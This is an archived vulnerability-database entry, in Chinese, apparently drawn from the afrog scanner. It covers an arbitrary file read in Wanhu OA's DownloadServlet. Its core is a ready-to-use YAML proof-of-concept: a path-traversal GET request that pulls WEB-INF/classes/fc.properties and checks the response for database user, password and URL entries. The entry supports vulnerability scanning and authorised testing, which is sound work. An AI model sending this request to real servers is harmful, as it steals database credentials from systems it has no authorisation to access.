---
title: 'wanhu-oa-downloadservlet-file-read: 万户OA DownloadServlet 任意文件读取漏洞'
cve: ''
severity: 高危
type: ''
vendor: 万户
product: 万户OA DownloadServlet
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/vulnerability/wanhu-oa-downloadservlet-file-read.yaml
biupoc_url: https://poc.biu.life/ti/rExpihyKAGMTYgsKe1q2EhkpE4GeJQNedEiXJoa1HtDj-RCz2WP6BzsqKHAzGV4UGUW1_gZpgkfePuzrCaujixLk2Q6RQ2NDt6Asixvk5JfWjxFy41fcUxvoj1GWCrEQdYeSgvEkyg
references:
- https://www.cnblogs.com/pursue-security/p/17677471.html
- https://peiqi.wgpsec.org/wiki/oa/%E4%B8%87%E6%88%B7OA/%E4%B8%87%E6%88%B7OA%20DownloadServlet%20%E4%BB%BB%E6%84%8F%E6%96%87%E4%BB%B6%E8%AF%BB%E5%8F%96%E6%BC%8F%E6%B4%9E.html
- https://cn-sec.com/archives/1484074.html
- https://www.duoweizhe.com/dwz_ldfx/40.html
- https://security.zone.ci/aliyun/ali_highrisk/303675.html
- https://buaq.net/go-155255.html
- https://s4e.io/tools/wanhu-oa-arbitrary-file-read-scanner
---

# wanhu-oa-downloadservlet-file-read: 万户OA DownloadServlet 任意文件读取漏洞

> 数据来源：[BiuPoC](https://poc.biu.life/ti/rExpihyKAGMTYgsKe1q2EhkpE4GeJQNedEiXJoa1HtDj-RCz2WP6BzsqKHAzGV4UGUW1_gZpgkfePuzrCaujixLk2Q6RQ2NDt6Asixvk5JfWjxFy41fcUxvoj1GWCrEQdYeSgvEkyg) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：万户OA DownloadServlet
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

万户OA DownloadServlet接口存在任意文件读取漏洞，攻击者通过漏洞可以读取服务器中的敏感文件，获取敏感信息app="万户网络-ezOFFICE"

## PoC

```yaml
id: wanhu-oa-downloadservlet-file-read

info:
  name: 万户OA DownloadServlet 任意文件读取漏洞
  author: zan8in
  severity: high
  description: |
    万户OA DownloadServlet接口存在任意文件读取漏洞，攻击者通过漏洞可以读取服务器中的敏感文件，获取敏感信息
    app="万户网络-ezOFFICE"
  reference:
    - http://wiki.peiqi.tech/wiki/oa/%E4%B8%87%E6%88%B7OA/%E4%B8%87%E6%88%B7OA%20DownloadServlet%20%E4%BB%BB%E6%84%8F%E6%96%87%E4%BB%B6%E8%AF%BB%E5%8F%96%E6%BC%8F%E6%B4%9E.html

rules:
  r0:
    request:
      method: GET
      path: /defaultroot/DownloadServlet?modeType=0&key=x&path=..&FileName=WEB-INF/classes/fc.properties&name=x&encrypt=x&cd=&downloadAll=2 
    expression: response.status == 200 && response.body.bcontains(b'ccerp.user')&& response.body.bcontains(b'ccerp.password') && response.body.bcontains(b'ccerp.url')
expression: r0()
```

独立文件：[`pocs/2025/2025_wanhu-oa-downloadservlet-file-read-万户oa-downloadservlet-任意文件读取漏洞.yaml`](../../pocs/2025/2025_wanhu-oa-downloadservlet-file-read-万户oa-downloadservlet-任意文件读取漏洞.yaml)


## 参考链接

- 来源：https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/vulnerability/wanhu-oa-downloadservlet-file-read.yaml
- https://www.cnblogs.com/pursue-security/p/17677471.html
- https://peiqi.wgpsec.org/wiki/oa/%E4%B8%87%E6%88%B7OA/%E4%B8%87%E6%88%B7OA%20DownloadServlet%20%E4%BB%BB%E6%84%8F%E6%96%87%E4%BB%B6%E8%AF%BB%E5%8F%96%E6%BC%8F%E6%B4%9E.html
- https://cn-sec.com/archives/1484074.html
- https://www.duoweizhe.com/dwz_ldfx/40.html
- https://security.zone.ci/aliyun/ali_highrisk/303675.html
- https://buaq.net/go-155255.html
- https://s4e.io/tools/wanhu-oa-arbitrary-file-read-scanner
